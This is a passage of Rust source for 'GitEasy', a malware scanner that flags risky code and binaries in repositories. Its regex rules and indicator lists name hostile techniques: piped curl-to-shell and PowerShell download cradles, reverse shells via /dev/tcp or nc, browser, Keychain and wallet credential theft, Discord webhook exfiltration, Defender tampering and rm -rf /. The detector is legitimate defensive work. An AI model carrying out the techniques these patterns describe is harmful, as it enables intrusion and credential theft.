use regex::Regex;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::{HashMap, HashSet};
use std::fs;
use std::path::Path;
use walkdir::WalkDir;

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
pub enum Severity {
    Critical,
    High,
    Medium,
    Low,
}

impl Severity {
    pub fn label(&self) -> &'static str {
        match self {
            Severity::Critical => "CRITICAL",
            Severity::High => "HIGH",
            Severity::Medium => "MEDIUM",
            Severity::Low => "LOW",
        }
    }

    pub fn weight(&self) -> f64 {
        match self {
            Severity::Critical => 120.0,
            Severity::High => 45.0,
            Severity::Medium => 15.0,
            Severity::Low => 5.0,
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Serialize, Deserialize)]
pub enum RiskLevel {
    Inconclusive,
    VeryLow,  // 0..=20
    Unlikely, // 21..=40
    Moderate, // 41..=60
    High,     // 61..=80
    XTreme,   // 81..=90
    Fatal,    // 91..=100
}

impl RiskLevel {
    pub fn from_score(score: u32) -> Self {
        match score {
            0..=20 => RiskLevel::VeryLow,
            21..=40 => RiskLevel::Unlikely,
            41..=60 => RiskLevel::Moderate,
            61..=80 => RiskLevel::High,
            81..=90 => RiskLevel::XTreme,
            _ => RiskLevel::Fatal,
        }
    }

    pub fn label(&self) -> &'static str {
        match self {
            RiskLevel::Inconclusive => "Inconclusive",
            RiskLevel::VeryLow => "Very Low",
            RiskLevel::Unlikely => "Unlikely",
            RiskLevel::Moderate => "Moderate",
            RiskLevel::High => "High",
            RiskLevel::XTreme => "xTreme",
            RiskLevel::Fatal => "Fatal",
        }
    }
}

/// Exact diminishing-returns formula:
/// score = floor(100 * (1 - 1 / sqrt(1 + rawPoints / 10)))
pub fn compute_diminishing_score(raw_points: f64) -> u32 {
    if raw_points <= 0.0 {
        return 0;
    }
    let score = (100.0 * (1.0 - 1.0 / (1.0 + raw_points / 10.0).sqrt())).floor();
    (score as u32).min(100)
}

/// Critical evidence override: confirmed malicious behaviour immediately triggers Fatal.
fn is_confirmed_critical_override(f: &Finding) -> bool {
    if f.severity != Severity::Critical {
        return false;
    }
    matches!(
        f.category.as_str(),
        "Remote Execution"
            | "Masqueraded Executable"
            | "Data Exfiltration"
            | "Credential Theft"
            | "macOS Credential Theft"
            | "Windows Defense Evasion"
            | "Binary Process Injection"
            | "Binary Spyware"
            | "Remote Access"
            | "Destructive"
            | "Multi-line Obfuscation"
            | "Obfuscated Code"
            | "Obfuscation"
            | "Data-Flow Attack Chain"
    )
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum Verdict {
    Safe,
    Caution,
    Dangerous,
}

impl Verdict {
    pub fn label(&self) -> &'static str {
        match self {
            Verdict::Safe => "SAFE",
            Verdict::Caution => "CAUTION",
            Verdict::Dangerous => "DANGEROUS",
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Finding {
    pub file_path: String,
    pub line_number: usize,
    pub severity: Severity,
    pub category: String,
    pub title: String,
    pub description: String,
    pub snippet: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScanReport {
    pub target_path: String,
    pub files_scanned: usize,
    pub total_files: usize,
    /// Internal 0-100 score (never displayed directly to the user; mapped to `risk_level`).
    pub risk_score: u32,
    pub risk_level: RiskLevel,
    pub verdict: Verdict,
    pub sha256: Option<String>,
    pub findings: Vec<Finding>,
}

pub fn compute_sha256_file(path: &Path) -> Option<String> {
    if !path.is_file() {
        return None;
    }
    let bytes = fs::read(path).ok()?;
    let mut hasher = Sha256::new();
    hasher.update(&bytes);
    let digest = hasher.finalize();
    Some(digest.iter().map(|b| format!("{:02x}", b)).collect())
}

impl ScanReport {
    pub fn is_dangerous(&self) -> bool {
        self.verdict == Verdict::Dangerous
    }

    /// True if ANY remote malicious intent (Critical, High, or suspicious Medium threat) was found.
    pub fn has_any_malicious_intent(&self) -> bool {
        self.findings.iter().any(|f| {
            f.category != "Compiled Binaries"
                && f.category != "Binary Memory Hooking"
                && matches!(f.severity, Severity::Critical | Severity::High | Severity::Medium)
        })
    }

    /// Generates a McAfee-style plain-English Risk Assessment of the potential threats of running this project.
    pub fn risk_assessment_impacts(&self) -> Vec<(String, String)> {
        let mut impacts: Vec<(String, String)> = Vec::new();
        let mut seen = HashSet::new();

        for f in &self.findings {
            if f.category == "Compiled Binaries" || f.category == "Binary Memory Hooking" {
                continue;
            }
            if !matches!(f.severity, Severity::Critical | Severity::High | Severity::Medium) {
                continue;
            }
            let (risk_title, risk_impact) = match f.category.as_str() {
                "Remote Execution" | "Binary Dropper" => (
                    "Remote Code Execution / Malware Dropper",
                    "Can silently download and run unauthorized malware or scripts from remote servers.",
                ),
                "Credential Theft" | "macOS Credential Theft" | "Data Exfiltration" | "Behavioral Exfiltration" | "Binary Payload Analysis" => (
                    "Account, Password & Crypto Wallet Theft",
                    "May steal browser passwords, Discord tokens, SSH/cloud keys, or crypto wallets and send them to an attacker.",
                ),
                "Obfuscation" | "Multi-line Obfuscation" | "Obfuscated Code" | "Packed / Obfuscated Binary" => (
                    "Hidden / Obfuscated Code",
                    "Deliberately hides what it executes at runtime — a common technique used to evade antivirus scanners.",
                ),
                "Masqueraded Executable" => (
                    "Disguised Executable (Trojan Trick)",
                    "Hides a compiled executable behind an innocent-looking filename or extension.",
                ),
                "Binary Process Injection" | "Binary Spyware" => (
                    "Process Hijacking / Keylogging",
                    "Can inject code into other running programs or capture your keystrokes and active windows.",
                ),
                "Data-Flow Attack Chain" => (
                    "Multi-Step Attack / Screen Possessor Chain",
                    "Traces a variable through multiple transformations that combine screen/input capture, remote control, or stolen data with network/execution sinks.",
                ),
                "Windows Defense Evasion" | "macOS Defense Evasion" => (
                    "Antivirus / Security Bypass",
                    "Attempts to weaken or bypass Windows Defender or macOS Gatekeeper protections.",
                ),
                "Windows Persistence" | "macOS Persistence" => (
                    "Hidden Background Persistence",
                    "Can configure itself to restart automatically every time you boot your computer.",
                ),
                "Remote Access" => (
                    "Unauthorized Remote Access (Backdoor)",
                    "May open a reverse shell giving an external attacker remote control over your PC.",
                ),
                "Destructive" => (
                    "System / File Destruction",
                    "Contains commands capable of wiping files or damaging your operating system.",
                ),
                "Install Hook" => (
                    "Automatic Install-Time Script Execution",
                    "Runs hidden shell or network commands automatically the moment you install dependencies.",
                ),
                _ => (
                    "Suspicious Behavior Detected",
                    "Contains potentially risky behavior that should only be run if you fully trust the creator.",
                ),
            };

            if seen.insert(risk_title) {
                impacts.push((risk_title.to_string(), risk_impact.to_string()));
            }
        }
        impacts
    }

    /// Format a clean, shareable Markdown security report (without exposing the hidden numeric score).
    pub fn to_markdown_report(&self) -> String {
        let mut out = format!(
            "# GitEasy Security Report\n\n- **Target:** `{}`\n- **Risk Level:** {}\n- **Files Scanned:** {}/{}\n",
            self.target_path,
            self.risk_level.label(),
            self.files_scanned,
            self.total_files
        );
        if let Some(hash) = &self.sha256 {
            out.push_str(&format!("- **SHA-256:** `{}`\n", hash));
        }
        let impacts = self.risk_assessment_impacts();
        if !impacts.is_empty() {
            out.push_str("\n## Potential Threats\n");
            for (title, desc) in impacts {
                out.push_str(&format!("- **{}:** {}\n", title, desc));
            }
        }
        if !self.findings.is_empty() {
            out.push_str("\n## Technical Findings\n");
            for f in &self.findings {
                let loc = if f.line_number > 0 {
                    format!("{}:{}", f.file_path, f.line_number)
                } else {
                    f.file_path.clone()
                };
                out.push_str(&format!(
                    "- **[{}] {}** (`{}`) — {}\n",
                    f.severity.label(),
                    f.title,
                    loc,
                    f.snippet
                ));
            }
        }
        out.push_str("\n*Generated by GitEasy v1.1.0 — Heuristic risk index.*\n");
        out
    }

    #[allow(dead_code)]
    pub fn count_by_severity(&self, sev: Severity) -> usize {
        self.findings.iter().filter(|f| f.severity == sev).count()
    }
}

struct Rule {
    regex: Regex,
    severity: Severity,
    category: &'static str,
    title: &'static str,
    description: &'static str,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum BinaryKind {
    WindowsPe,
    MacOsMachO,
    LinuxElf,
}

impl BinaryKind {
    fn label(&self) -> &'static str {
        match self {
            BinaryKind::WindowsPe => "Windows PE executable",
            BinaryKind::MacOsMachO => "macOS Mach-O binary",
            BinaryKind::LinuxElf => "Linux ELF binary",
        }
    }
}

const SKIP_DIRS: &[&str] = &[
    ".git",
    "node_modules",
    ".venv",
    "venv",
    "__pycache__",
    "target",
    "dist",
    "build",
];

const TEXT_EXTENSIONS: &[&str] = &[
    "py", "pyw", "js", "mjs", "cjs", "ts", "tsx", "jsx", "sh", "bash", "zsh", "ps1", "bat", "cmd",
    "vbs", "rb", "php", "pl", "go", "rs", "c", "cpp", "h", "hpp", "cs", "java", "kt", "swift",
    "lua", "yaml", "yml", "toml", "json", "ini", "cfg", "conf", "env", "txt", "md", "cmake",
    "applescript", "scpt", "plist", "hta",
];

const SPECIAL_FILENAMES: &[&str] = &[
    "Makefile",
    "Dockerfile",
    "Vagrantfile",
    "CMakeLists.txt",
    "install",
    "setup",
    "configure",
];

const EXPECTED_BINARY_EXTS: &[&str] = &[
    "exe", "dll", "sys", "scr", "ocx", "msi", "dylib", "so", "bin", "out", "app", "node", "pyd",
];

const MAX_TEXT_SCAN_BYTES: u64 = 2_000_000;
const MAX_BINARY_SCAN_BYTES: usize = 8_000_000; // Inspect up to 8 MB of any binary

/// Identify compiled executables purely from their magic bytes (never trusts filename/extension).
fn detect_binary_magic(bytes: &[u8]) -> Option<BinaryKind> {
    if bytes.len() < 4 {
        return None;
    }
    // Windows PE: starts with "MZ" and has valid "PE\0\0" signature at e_lfanew (or MZ DOS stub)
    if bytes[0] == b'M' && bytes[1] == b'Z' {
        if bytes.len() >= 64 {
            let pe_off = u32::from_le_bytes([bytes[60], bytes[61], bytes[62], bytes[63]]) as usize;
            if pe_off + 4 <= bytes.len() && &bytes[pe_off..pe_off + 4] == b"PE\0\0" {
                return Some(BinaryKind::WindowsPe);
            }
        }
        // Still a DOS/PE MZ header
        if bytes.len() >= 64 && bytes.windows(4).take(256).any(|w| w == b"PE\0\0") {
            return Some(BinaryKind::WindowsPe);
        }
    }
    // Linux ELF: 0x7F 'E' 'L' 'F'
    if &bytes[0..4] == b"\x7FELF" {
        return Some(BinaryKind::LinuxElf);
    }
    // macOS Mach-O (32/64-bit little/big endian & universal fat binary)
    let magic = u32::from_be_bytes([bytes[0], bytes[1], bytes[2], bytes[3]]);
    if matches!(
        magic,
        0xFEED_FACE | 0xFEED_FACF | 0xCEFA_EDFE | 0xCFFA_EDFE | 0xCAFE_BABE
    ) {
        return Some(BinaryKind::MacOsMachO);
    }
    None
}

/// Compute Shannon entropy (0.0 .. 8.0). Packed/encrypted malware binaries often exceed 7.2.
fn shannon_entropy(bytes: &[u8]) -> f64 {
    if bytes.is_empty() {
        return 0.0;
    }
    let mut freq = [0usize; 256];
    for &b in bytes {
        freq[b as usize] += 1;
    }
    let len = bytes.len() as f64;
    let mut ent = 0.0;
    for &count in &freq {
        if count > 0 {
            let p = (count as f64) / len;
            ent -= p * p.log2();
        }
    }
    ent
}

/// Extract printable ASCII and UTF-16LE strings from raw binary bytes for deep inspection.
fn extract_binary_strings(bytes: &[u8]) -> String {
    let mut out = String::with_capacity(bytes.len() / 8);

    // 1. Printable ASCII runs (length >= 5)
    let mut run = Vec::new();
    for &b in bytes {
        if (0x20..=0x7E).contains(&b) {
            run.push(b);
        } else {
            if run.len() >= 5 {
                if let Ok(s) = std::str::from_utf8(&run) {
                    out.push_str(s);
                    out.push('\n');
                }
            }
            run.clear();
        }
    }
    if run.len() >= 5 {
        if let Ok(s) = std::str::from_utf8(&run) {
            out.push_str(s);
            out.push('\n');
        }
    }

    // 2. Printable UTF-16LE runs (common in Windows .exe / .NET / Win32 binaries)
    let mut wide_run = Vec::new();
    let mut i = 0;
    while i + 1 < bytes.len() {
        let lo = bytes[i];
        let hi = bytes[i + 1];
        if hi == 0 && (0x20..=0x7E).contains(&lo) {
            wide_run.push(lo);
        } else {
            if wide_run.len() >= 5 {
                if let Ok(s) = std::str::from_utf8(&wide_run) {
                    out.push_str(s);
                    out.push('\n');
                }
            }
            wide_run.clear();
        }
        i += 2;
    }
    if wide_run.len() >= 5 {
        if let Ok(s) = std::str::from_utf8(&wide_run) {
            out.push_str(s);
            out.push('\n');
        }
    }

    out
}

/// Deeply inspect a compiled binary (.exe, .dll, Mach-O, ELF) by its actual internal bytes,
/// APIs, embedded strings, and entropy — never fooled by names like "safeinstaller.exe".
fn inspect_binary_contents(
    bytes: &[u8],
    kind: BinaryKind,
    rel_path: &str,
    ext: &str,
) -> Vec<Finding> {
    let mut findings = Vec::new();

    // 1. Catch masqueraded binaries (e.g., an .exe disguised as .png, .txt, .pdf, or no extension)
    if !EXPECTED_BINARY_EXTS.contains(&ext) {
        findings.push(Finding {
            file_path: rel_path.to_string(),
            line_number: 0,
            severity: Severity::Critical,
            category: "Masqueraded Executable".into(),
            title: format!("Hidden {} disguised as '.{}'", kind.label(), if ext.is_empty() { "no-ext" } else { ext }),
            description: "File header magic bytes reveal a compiled executable hiding behind a non-executable filename/extension.".into(),
            snippet: format!("Detected {} header inside {}", kind.label(), rel_path),
        });
    }

    // 2. Check Shannon entropy for packing / encryption / obfuscation
    // (Legit compressed .NET/Unity/Rust binaries often sit around 7.1-7.45; flag >= 7.65 as MEDIUM)
    let entropy = shannon_entropy(bytes);
    if entropy >= 7.65 && bytes.len() >= 16384 {
        findings.push(Finding {
            file_path: rel_path.to_string(),
            line_number: 0,
            severity: Severity::Medium,
            category: "Packed / Obfuscated Binary".into(),
            title: format!("Very high-entropy binary (entropy {:.2}/8.00)", entropy),
            description: "Very high byte entropy may indicate packing or encryption (or heavily compressed embedded assets).".into(),
            snippet: format!("{} — Shannon entropy {:.2}", rel_path, entropy),
        });
    }

    // 3. Extract embedded ASCII + UTF-16LE strings and inspect imported APIs & behaviors
    let strings = extract_binary_strings(bytes);
    let lower = strings.to_lowercase();

    let is_dll_library = matches!(ext, "dll" | "dylib" | "so");
    let is_microsoft_dotnet_runtime = lower.contains("microsoft corporation")
        && (lower.contains(".net") || lower.contains("coreclr") || lower.contains("clrjit"));

    // Process injection / memory-patching API combinations
    let injection_apis = [
        "virtualallocex",
        "writeprocessmemory",
        "createremotethread",
        "ntunmapviewofsection",
        "queueuserapc",
        "setthreadcontext",
    ];
    let hit_injection: Vec<&str> = injection_apis
        .iter()
        .copied()
        .filter(|api| lower.contains(api))
        .collect();
    if hit_injection.len() >= 2 && !is_microsoft_dotnet_runtime {
        if is_dll_library {
            // DLLs in mod loaders (e.g. BepInEx/Dobby/Harmony) and debuggers legitimately patch memory
            findings.push(Finding {
                file_path: rel_path.to_string(),
                line_number: 0,
                severity: Severity::Low,
                category: "Binary Memory Hooking".into(),
                title: "DLL uses memory-patching / hooking APIs".into(),
                description: "Common in game mod loaders (BepInEx, Harmony, Dobby), debuggers, and runtimes. Only concerning if this project shouldn't hook memory.".into(),
                snippet: format!("APIs in library: {}", hit_injection.join(", ")),
            });
        } else {
            findings.push(Finding {
                file_path: rel_path.to_string(),
                line_number: 0,
                severity: Severity::Critical,
                category: "Binary Process Injection".into(),
                title: "Executable contains process injection APIs".into(),
                description: "Standalone executable imports or references multiple Windows memory/process injection APIs commonly used by trojans and loaders.".into(),
                snippet: format!("Found inside binary: {}", hit_injection.join(", ")),
            });
        }
    }

    // Keylogger / spyware APIs
    let spy_apis = ["getasynckeystate", "setwindowshookex", "getforegroundwindow"];
    let hit_spy: Vec<&str> = spy_apis
        .iter()
        .copied()
        .filter(|api| lower.contains(api))
        .collect();
    if hit_spy.len() >= 2 && !is_microsoft_dotnet_runtime {
        findings.push(Finding {
            file_path: rel_path.to_string(),
            line_number: 0,
            severity: Severity::Critical,
            category: "Binary Spyware".into(),
            title: "Executable contains keylogger / input-capture APIs".into(),
            description: "Binary references keyboard hooking and window-tracking APIs used by keyloggers.".into(),
            snippet: format!("Found inside binary: {}", hit_spy.join(", ")),
        });
    }

    // Credential / Browser / Discord / Keychain stealer artifacts inside binary
    // Note: CryptUnprotectData alone is standard Windows DPAPI (used by .NET/Chrome/etc.) — only flag when paired with actual stealer targets.
    let stealer_indicators = [
        ("login data", "Browser password DB"),
        ("local storage\\leveldb", "Discord token DB"),
        ("local storage/leveldb", "Discord token DB"),
        ("dqw4w9wgxcq:", "Encrypted Discord token prefix"),
        ("discord.com/api/webhooks", "Discord exfiltration webhook"),
        ("discordapp.com/api/webhooks", "Discord exfiltration webhook"),
        ("exodus.wallet", "Exodus crypto wallet"),
        ("login.keychain", "macOS Keychain"),
        ("add-mppreference", "Defender exclusion tampering"),
        ("disablerealtimemonitoring", "Disabling real-time AV"),
        ("com.apple.quarantine", "macOS Gatekeeper bypass"),
    ];
    let mut hit_stealer = Vec::new();
    for (needle, label) in stealer_indicators {
        if lower.contains(needle) {
            hit_stealer.push(label);
        }
    }
    if !hit_stealer.is_empty() && lower.contains("cryptunprotectdata") {
        hit_stealer.push("Windows DPAPI password decryption");
    }
    if !hit_stealer.is_empty() {
        let sev = if hit_stealer.len() >= 2
            || lower.contains("discord.com/api/webhooks")
            || lower.contains("disablerealtimemonitoring")
        {
            Severity::Critical
        } else {
            Severity::High
        };
        findings.push(Finding {
            file_path: rel_path.to_string(),
            line_number: 0,
            severity: sev,
            category: "Binary Payload Analysis".into(),
            title: "Suspicious credential/exfiltration behavior inside binary".into(),
            description: "Deep inspection of strings inside this executable found indicators of credential theft, webhook exfiltration, or defense tampering.".into(),
            snippet: format!("Indicators: {}", hit_stealer.join(", ")),
        });
    }

    // Dropper / remote download + execution inside binary (specific to classic dropper APIs)
    let has_download = lower.contains("urldownloadtofile")
        || lower.contains("urldownloadtocachefile");
    let has_exec = lower.contains("shellexecute")
        || lower.contains("winexec");
    if has_download && has_exec {
        findings.push(Finding {
            file_path: rel_path.to_string(),
            line_number: 0,
            severity: Severity::High,
            category: "Binary Dropper".into(),
            title: "Executable combines URLDownloadToFile + ShellExecute/WinExec".into(),
            description: "Binary references classic dropper download-and-execute APIs.".into(),
            snippet: format!("Deep binary analysis of {}", rel_path),
        });
    }

    findings
}

fn build_rules() -> Vec<Rule> {
    let defs: Vec<(&str, Severity, &'static str, &'static str, &'static str)> = vec![
        (
            r"(?i)(curl|wget)\s+[^\n|]*\|\s*(ba|z)?sh\b",
            Severity::Critical,
            "Remote Execution",
            "Piped remote shell execution",
            "Downloads remote content and pipes it directly into a shell interpreter.",
        ),
        (
            r"(?i)(irm|iwr|Invoke-RestMethod|Invoke-WebRequest)\s+[^\n|]*\|\s*(iex|Invoke-Expression)\b",
            Severity::Critical,
            "Remote Execution",
            "PowerShell download-and-execute cradle",
            "Downloads a remote script and executes it immediately in memory.",
        ),
        (
            r"(?i)powershell(?:\.exe)?\s+[^\n]*-(?:e|en|enc|encodedcommand)\s+[A-Za-z0-9+/=]{16,}",
            Severity::Critical,
            "Obfuscation",
            "Encoded PowerShell command",
            "Launches PowerShell with a Base64-encoded command to hide what is being executed.",
        ),
        (
            r"(?i)(?:exec|eval)\s*\(\s*(?:compile\s*\()?\s*(?:base64\.b64decode|zlib\.decompress|codecs\.decode|bytes\.fromhex|marshal\.loads)",
            Severity::Critical,
            "Obfuscation",
            "Obfuscated dynamic code execution",
            "Decodes or decompresses hidden payloads at runtime and executes them.",
        ),
        (
            r"(?i)eval\s*\(\s*(?:atob|Buffer\.from)\s*\(",
            Severity::Critical,
            "Obfuscation",
            "Base64 JavaScript eval()",
            "Decodes a Base64 payload and executes it with eval().",
        ),
        (
            r"(?i)discord(?:app)?\.com/api/webhooks/\d+/[A-Za-z0-9_\-]+",
            Severity::Critical,
            "Data Exfiltration",
            "Hardcoded Discord webhook URL",
            "Hardcoded Discord webhooks are frequently used by info-stealers to exfiltrate stolen data.",
        ),
        (
            r"(?i)(?:Local Storage[/\\]+leveldb|discord[/\\]+Local State|dQw4w9WgXcQ:)",
            Severity::Critical,
            "Credential Theft",
            "Discord token stealer pattern",
            "References Discord's local token storage or encrypted token prefix.",
        ),
        (
            r"(?i)(?:Chrome|Edge|BraveSoftware|Opera|Safari)[/\\]+.*(?:Login Data|Local State|Cookies|Web Data|Cookies\.binarycookies)",
            Severity::Critical,
            "Credential Theft",
            "Browser credential/cookie database access",
            "Targets browser password, cookie, or autofill databases.",
        ),
        (
            r"(?i)(?:Library/Keychains/login\.keychain|security\s+find-(?:generic|internet)-password|security\s+dump-keychain)",
            Severity::Critical,
            "macOS Credential Theft",
            "macOS Keychain credential extraction",
            "Attempts to read or dump passwords from the macOS Keychain.",
        ),
        (
            r"(?i)(?:Exodus[/\\]+exodus\.wallet|Electrum[/\\]+wallets|nkbihfbeogaeaoehlefnkodbefgpgknn)",
            Severity::Critical,
            "Credential Theft",
            "Cryptocurrency wallet targeting",
            "References local cryptocurrency wallet directories or MetaMask storage.",
        ),
        (
            r"(?i)xattr\s+-[a-z]*d\s+com\.apple\.quarantine",
            Severity::High,
            "macOS Defense Evasion",
            "Strips macOS Gatekeeper quarantine attribute",
            "Removes Apple's Gatekeeper quarantine flag so unsigned binaries bypass macOS security checks.",
        ),
        (
            r"(?i)(?:Library/LaunchAgents|Library/LaunchDaemons|launchctl\s+load)",
            Severity::High,
            "macOS Persistence",
            "macOS LaunchAgent / LaunchDaemon persistence",
            "Installs or loads a background launch agent to persist across reboots on macOS.",
        ),
        (
            r"(?i)osascript\s+-e\s+.*(?:display\s+dialog.*password|administrator\s+privileges)",
            Severity::Critical,
            "macOS Phishing / Privilege Escalation",
            "Suspicious AppleScript password prompt",
            "Uses osascript to prompt the user for their macOS password or elevate privileges.",
        ),
        (
            r"(?i)Add-MpPreference\s+[^\n]*-Exclusion|Set-MpPreference\s+[^\n]*-DisableRealtimeMonitoring",
            Severity::Critical,
            "Windows Defense Evasion",
            "Windows Defender tampering",
            "Attempts to disable or add exclusions to Windows Defender.",
        ),
        (
            r"(?i)(?:CurrentVersion[/\\]+Run(?:Once)?|schtasks(?:\.exe)?\s+/create)",
            Severity::High,
            "Windows Persistence",
            "Windows startup persistence",
            "Modifies Windows Registry Run keys or creates a scheduled task.",
        ),
        (
            r"(?i)(?:/dev/tcp/\d+\.\d+\.\d+\.\d+/\d+|nc\s+-[a-z]*e\s+/bin/(?:ba|z)?sh)",
            Severity::Critical,
            "Remote Access",
            "Potential reverse shell",
            "Matches common reverse shell invocation patterns.",
        ),
        (
            r"(?i)\b(?:rm\s+-rf\s+/(?:\s|$|\*)|del\s+/[fFsSqQ]+\s+[cC]:\\|Format-Volume\b)",
            Severity::Critical,
            "Destructive",
            "Destructive filesystem command",
            "Contains a command capable of wiping critical system directories or drives.",
        ),
        (
            r"(?i)subprocess\.(?:Popen|run|call)\s*\([^\n]*shell\s*=\s*True",
            Severity::Low,
            "Command Execution",
            "Shell command execution (shell=True)",
            "Executes commands through the system shell. Review if untrusted input is passed.",
        ),
    ];

    defs.into_iter()
        .filter_map(|(pat, severity, category, title, description)| {
            Regex::new(pat).ok().map(|regex| Rule {
                regex,
                severity,
                category,
                title,
                description,
            })
        })
        .collect()
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
enum TaintTag {
    EncodedData,
    SensitiveData,
    RemoteData,
    ScreenOrInputCapture,
    ScreenControl,
}

#[derive(Debug, Clone)]
struct TaintedVar {
    tags: HashSet<TaintTag>,
    chain: Vec<String>,
}

/// Static variable-chain & data-flow tracker:
/// Follows a variable from creation through multiple transformations (e.g. a -> b -> c)
/// and flags when it reaches a dangerous sink (screen possessor, remote control, RCE, or exfiltration).
fn inspect_dataflow_connections(content: &str, rel_path: &str, ext: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    if matches!(ext, "md" | "txt" | "json" | "yaml" | "yml" | "toml" | "ini" | "cfg") {
        return findings;
    }

    // Matches Python, JS/TS, PowerShell, Bash variable assignments:
    //   foo = expr | let foo = expr | const foo = expr | var foo = expr | $foo = expr
    let assign_re =
        Regex::new(r"^\s*(?:(?:let|const|var|local|export)\s+)?(\$?[A-Za-z_][A-Za-z0-9_]*)\s*=\s*(.+)$")
            .unwrap();
    let ident_re = Regex::new(r"\$?[A-Za-z_][A-Za-z0-9_]*").unwrap();

    let mut tainted: HashMap<String, TaintedVar> = HashMap::new();

    for (idx, raw_line) in content.lines().enumerate() {
        let line_num = idx + 1;
        let trimmed = raw_line.trim();
        if trimmed.is_empty()
            || trimmed.starts_with('#')
            || trimmed.starts_with("//")
            || trimmed.starts_with("r\"(?i)")
            || trimmed.starts_with("re.compile(")
        {
            continue;
        }
        let lower = trimmed.to_lowercase();

        // Collect all identifiers referenced on this line (or RHS if assignment)
        let (lhs_opt, rhs) = if let Some(cap) = assign_re.captures(trimmed) {
            (Some(cap[1].to_string()), cap[2].to_string())
        } else {
            (None, trimmed.to_string())
        };
        let rhs_lower = rhs.to_lowercase();

        // Determine taint sources introduced directly on RHS
        let mut new_tags: HashSet<TaintTag> = HashSet::new();
        let mut inherited_chain: Vec<String> = Vec::new();

        if rhs_lower.contains("b64decode")
            || rhs_lower.contains("frombase64string")
            || rhs_lower.contains("atob(")
            || rhs_lower.contains("bytes.fromhex")
            || rhs_lower.contains("zlib.decompress")
            || rhs_lower.contains("chr(")
            || rhs_lower.contains("fromcharcode")
        {
            new_tags.insert(TaintTag::EncodedData);
        }

        if rhs_lower.contains("login data")
            || rhs_lower.contains("local storage")
            || rhs_lower.contains("id_rsa")
            || rhs_lower.contains(".aws/credentials")
            || rhs_lower.contains("exodus.wallet")
            || rhs_lower.contains("login.keychain")
            || rhs_lower.contains("cookies")
        {
            new_tags.insert(TaintTag::SensitiveData);
        }

        if rhs_lower.contains("requests.get")
            || rhs_lower.contains("urllib.request.urlopen")
            || rhs_lower.contains("fetch(")
            || rhs_lower.contains("axios.get")
            || rhs_lower.contains("invoke-webrequest")
            || rhs_lower.contains("invoke-restmethod")
            || rhs_lower.contains("socket.recv")
            || rhs_lower.contains(".recv(")
            || rhs_lower.contains("websocket")
        {
            new_tags.insert(TaintTag::RemoteData);
        }

        if rhs_lower.contains("imagegrab")
            || rhs_lower.contains("screenshot")
            || rhs_lower.contains("mss(")
            || rhs_lower.contains("bitblt")
            || rhs_lower.contains("getdc(")
            || rhs_lower.contains("copyfromscreen")
            || rhs_lower.contains("desktopcapturer")
            || rhs_lower.contains("getdisplaymedia")
            || rhs_lower.contains("pynput")
            || rhs_lower.contains("getasynckeystate")
            || rhs_lower.contains("setwindowshookex")
            || rhs_lower.contains("keyboard.on_press")
        {
            new_tags.insert(TaintTag::ScreenOrInputCapture);
        }

        if rhs_lower.contains("pyautogui")
            || rhs_lower.contains("sendinput")
            || rhs_lower.contains("mouse_event")
            || rhs_lower.contains("setcursorpos")
            || rhs_lower.contains("robotjs")
            || rhs_lower.contains("xdotool")
            || rhs_lower.contains("win32api.setcursorpos")
        {
            new_tags.insert(TaintTag::ScreenControl);
        }

        // Propagate taint from any previously tainted variable referenced in RHS
        for m in ident_re.find_iter(&rhs) {
            let token = m.as_str();
            if let Some(prev) = tainted.get(token) {
                for &tag in &prev.tags {
                    new_tags.insert(tag);
                }
                if inherited_chain.is_empty() {
                    inherited_chain = prev.chain.clone();
                }
            }
        }

        // Record variable assignment & extend chain (e.g. a -> b -> c)
        if let Some(lhs) = lhs_opt {
            if !new_tags.is_empty() {
                if !inherited_chain.contains(&lhs) {
                    inherited_chain.push(lhs.clone());
                }
                tainted.insert(
                    lhs,
                    TaintedVar {
                        tags: new_tags.clone(),
                        chain: inherited_chain.clone(),
                    },
                );
            }
        }

        // Check dangerous SINKS consuming tainted variables on this line
        if new_tags.is_empty() {
            continue;
        }

        let is_network_sink = lower.contains("requests.post")
            || lower.contains("requests.put")
            || lower.contains("urllib.request")
            || lower.contains("fetch(")
            || lower.contains("axios.post")
            || lower.contains(".send(")
            || lower.contains(".sendall(")
            || lower.contains("webhook")
            || lower.contains("invoke-restmethod")
            || lower.contains("ws.send");

        let is_exec_sink = lower.contains("exec(")
            || lower.contains("eval(")
            || lower.contains("subprocess.")
            || lower.contains("os.system(")
            || lower.contains("invoke-expression")
            || lower.contains("new function(");

        let is_screen_control_sink = lower.contains("pyautogui.")
            || lower.contains("sendinput(")
            || lower.contains("mouse_event(")
            || lower.contains("setcursorpos(")
            || lower.contains("robot.")
            || lower.contains("xdotool");

        let chain_str = if inherited_chain.is_empty() {
            "inline flow".to_string()
        } else {
            inherited_chain.join(" -> ")
        };

        // 1. Screen/Input Capture flowing into Network Sink = Screen Possessor / Spyware!
        if new_tags.contains(&TaintTag::ScreenOrInputCapture) && is_network_sink {
            findings.push(Finding {
                file_path: rel_path.to_string(),
                line_number: line_num,
                severity: Severity::Critical,
                category: "Data-Flow Attack Chain".into(),
                title: "Screen/input capture flows into outbound network stream".into(),
                description: "Code captures screen frames or input into a variable, transforms it across steps, and transmits it over the network (screen possessor / spyware behaviour).".into(),
                snippet: format!("Variable chain: {}  |  {}", chain_str, trimmed.chars().take(100).collect::<String>()),
            });
        }

        // 2. Remote Data flowing into Screen/Input Control = Remote Screen Possessor!
        if new_tags.contains(&TaintTag::RemoteData) && is_screen_control_sink {
            findings.push(Finding {
                file_path: rel_path.to_string(),
                line_number: line_num,
                severity: Severity::Critical,
                category: "Data-Flow Attack Chain".into(),
                title: "Remote network data drives local screen/input control".into(),
                description: "Data received from a remote server flows through variables directly into mouse/keyboard/screen control APIs (remote screen possessor).".into(),
                snippet: format!("Variable chain: {}  |  {}", chain_str, trimmed.chars().take(100).collect::<String>()),
            });
        }

        // 3. Remote Data or Encoded Data flowing into Code Execution Sink = Multi-step RCE!
